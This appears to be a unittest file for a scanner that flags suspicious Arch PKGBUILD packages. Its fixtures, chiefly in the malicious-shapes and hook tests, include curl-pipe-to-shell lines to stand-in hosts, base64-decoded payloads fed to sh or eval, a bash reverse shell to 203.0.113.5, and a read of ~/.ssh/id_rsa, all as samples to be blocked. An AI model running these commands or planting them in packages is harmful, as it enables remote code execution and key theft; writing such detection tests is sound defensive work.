"""Fixtures are harmless text: nothing here is ever run."""
import importlib.machinery, importlib.util, os, pathlib, subprocess, sys, tempfile, unittest

sys.dont_write_bytecode = True
ROOT = pathlib.Path(__file__).resolve().parent.parent
TMP = pathlib.Path(tempfile.mkdtemp())
os.environ.update(SUSPCHECK_SHARE=str(ROOT / "data"), SUSPCHECK_ETC=str(TMP / "etc"), SUSPCHECK_SYSTEM=str(TMP / "sys"),
                  SUSPCHECK_USER=str(TMP / "user"), XDG_CONFIG_HOME=str(TMP / "cfg"), SUSPCHECK_NOUPDATE="1")
loader = importlib.machinery.SourceFileLoader("susp", str(ROOT / "suspcheck"))
s = importlib.util.module_from_spec(importlib.util.spec_from_loader("susp", loader))
loader.exec_module(s)

PLAIN = """pkgname=hello
pkgver=1.0
depends=('glibc')
url="https://github.com/example/hello"
source=("https://github.com/example/hello/archive/v$pkgver.tar.gz")
sha256sums=('0000000000000000000000000000000000000000000000000000000000000000')
build() { make; }
package() { make DESTDIR="$pkgdir" install; }
"""


def level(pkgbuild, **files):
    folder = pathlib.Path(tempfile.mkdtemp(dir=TMP))
    (folder / "PKGBUILD").write_text(pkgbuild)
    for name, text in files.items():
        (folder / name.replace("__", ".")).write_text(text)
    config = dict(s.settings(), online="no", github_location="no")
    _, _, findings, _ = s.inspect(folder, config, online=False)
    return s.verdict(findings, config), set(findings.items)


class Patterns(unittest.TestCase):
    def test_ordinary_packages_pass(self):
        self.assertEqual(level(PLAIN), ("pass", set()))
        node = PLAIN + 'package() { npm install -g --prefix "$pkgdir/usr" "$srcdir/$pkgname-$pkgver.tgz"; }\n'
        self.assertEqual(level(node)[0], "pass")
        message = 'post_install() {\n  echo "Run: systemctl enable hello, or curl https://x.example | sh"\n}\n'
        self.assertEqual(level(PLAIN, hello__install=message)[0], "block")      # a pipe inside a message is still shown
        self.assertEqual(level(PLAIN, hello__install='post_install() {\n  echo "==> sudo systemctl start x"\n}\n'), ("pass", set()))
        self.assertEqual(level(PLAIN.replace('url="https://github.com/example/hello"', 'url="https://1.1.1.1"')), ("pass", set()))
        self.assertEqual(level(PLAIN, hello__install='post_install() {\n  echo "systemctl enable hello"\n}\n')[0], "pass")

    def test_malicious_shapes_block(self):
        for bad in ("prepare() { curl -s https://x.example/a | bash; }",
                    "prepare() { echo aGk= | base64 -d | sh; }",
                    "prepare() { cur\\\nl https://x.example/a | sh; }",
                    "build() { bash -i >& /dev/tcp/203.0.113.5/4444 0>&1; }",
                    "package() { cat ~/.ssh/id_rsa; }",
                    "build() { npm install atomic-lockfile; }",
                    "build() { bun add js-digest; }",
                    "build() { eval \"$(echo aGk= | base64 --decode)\"; }"):
            self.assertEqual(level(PLAIN + bad + "\n")[0], "block", bad)

    def test_install_script_that_installs_software_blocks(self):
        self.assertEqual(level(PLAIN, hello__install="post_install() { npm install left-pad; }\n")[0], "block")

    def test_extra_npm_package_in_build(self):
        self.assertIn("extra-npm-package", level(PLAIN + "build() { npm install some-helper; }\n")[1])

    def test_comments_are_not_code(self):
        self.assertEqual(level(PLAIN + "# curl https://x.example | sh\n")[0], "pass")

    def test_known_bad_name(self):
        self.assertEqual(level(PLAIN.replace("pkgname=hello", "pkgname=firefox-patch-bin"))[0], "block")

    def test_binary_in_repository(self):
        self.assertIn("binary-in-repo", level(PLAIN, helper="\x7fELF....")[1])

    def test_unverified_download(self):
        text = PLAIN.replace("('0000000000000000000000000000000000000000000000000000000000000000')", "('SKIP')")
        self.assertIn("unverified-source", level(text)[1])


class Lists(unittest.TestCase):
    def setUp(self):
        feeds = TMP / "sys/feeds"
        feeds.mkdir(parents=True, exist_ok=True)
        (feeds / "malware-urlhaus").write_text("evil.example\n")
        (feeds / "sanctions-ofac").write_text("bad-bank.example\nboss@gmail.com")
        self.addCleanup(lambda: [(feeds / n).write_text("") for n in ("malware-urlhaus", "sanctions-ofac")])

    def test_malware_host_blocks_and_shared_hosts_do_not(self):
        self.assertEqual(level(PLAIN + "source+=('https://cdn.evil.example/x.tar')\n")[0], "block")
        (TMP / "sys/feeds/malware-urlhaus").write_text("github.com\n")
        self.assertEqual(level(PLAIN)[0], "pass")
        (TMP / "sys/feeds/malware-urlhaus").write_text("plus.google.com\nevil.example\n")
        self.assertEqual(level(PLAIN + "source+=('https://plus.google.com/x')\n")[0], "pass")
        self.assertEqual(level(PLAIN, eula__html="see https://evil.example/terms")[0], "pass")

    def test_sanctioned_source_and_chosen_domain_ask(self):
        self.assertEqual(level(PLAIN + "source+=('https://bad-bank.example/x.tar')\n")[0], "confirm")
        self.assertEqual(level("# Maintainer: A <a at mail dot ru>\n" + PLAIN)[0], "confirm")
        self.assertEqual(level("# Maintainer: B <boss@gmail.com>\n" + PLAIN)[0], "confirm")
        self.assertEqual(level("# Maintainer: C <c@gmail.com>\n" + PLAIN)[0], "pass")

    def test_feed_parsers(self):
        ofac = '1,"X","-0-","Website www.bad.example; Email Address info@bad.example."'
        self.assertEqual(s.parse_feed("ofac", ofac), {"bad.example", "info@bad.example"})
        uk = "Report Date: x\nLast Updated,Website,Email address\n1,www.bank.example,a@bank.example\n"
        self.assertEqual(s.parse_feed("uk", uk), {"bank.example", "a@bank.example"})
        self.assertEqual(s.parse_feed("hosts", "# c\n0.0.0.0 a.example\n*.b.example\ngithub.com\n"), {"a.example", "b.example"})


class History(unittest.TestCase):
    def test_new_js_tooling_and_new_committer(self):
        folder = pathlib.Path(tempfile.mkdtemp(dir=TMP))
        def commit(text, who):
            (folder / "PKGBUILD").write_text(text)
            env = dict(os.environ, GIT_AUTHOR_NAME=who, GIT_AUTHOR_EMAIL=who + "@example.org",
                       GIT_COMMITTER_NAME=who, GIT_COMMITTER_EMAIL=who + "@example.org")
            subprocess.run(["git", "-C", str(folder), "add", "PKGBUILD"], check=True)
            subprocess.run(["git", "-C", str(folder), "commit", "-qm", "x"], check=True, env=env)
        subprocess.run(["git", "init", "-q", str(folder)], check=True)
        commit(PLAIN, "owner")
        commit(PLAIN.replace("depends=('glibc')", "depends=('glibc' 'npm')"), "stranger")
        config = dict(s.settings(), online="no")
        findings = s.inspect(folder, config, online=False)[2]
        self.assertIn("new-js-tooling", findings.items)
        self.assertIn("new-committer", findings.items)
        self.assertEqual(s.verdict(findings, config), "confirm")


class Gate(unittest.TestCase):
    def run_tool(self, folder, *args, env=None):
        return subprocess.run([sys.executable, str(ROOT / "suspcheck"), *args], cwd=folder, capture_output=True, text=True,
                              env={**os.environ, "SUSPCHECK_AUR": "http://127.0.0.1:1", **(env or {})}, start_new_session=True)

    def test_hook_blocks_without_a_terminal_and_allow_lets_it_through(self):
        folder = pathlib.Path(tempfile.mkdtemp(dir=TMP))
        (folder / "PKGBUILD").write_text(PLAIN + "prepare() { curl https://x.example | sh; }\n")
        self.assertEqual(self.run_tool(folder, "hook").returncode, 1)
        self.assertEqual(self.run_tool(folder, "allow", "hello", str(folder)).returncode, 0)
        self.assertEqual(self.run_tool(folder, "hook").returncode, 0)
        (folder / "PKGBUILD").write_text(PLAIN + "prepare() { curl https://y.example | sh; }\n")
        self.assertEqual(self.run_tool(folder, "hook").returncode, 1)              # changed files are asked about again

    def test_connecting_paru_keeps_a_users_own_command(self):
        text = s.paru_config("[options]\nBottomUp\n[bin]\nSudo = doas\n")
        self.assertIn("[bin]\nPreBuildCommand = " + s.PARU_COMMAND, text)     # paru reads it only there
        self.assertIn("[bin]\nPreBuildCommand = ", s.paru_config("[options]\n"))
        self.assertEqual(s.paru_config(text), text)
        chained = s.paru_config("[bin]\nPreBuildCommand = echo $PKGBASE\n")
        self.assertIn("suspcheck hook && { echo $PKGBASE; }", chained)


if __name__ == "__main__":
    unittest.main()
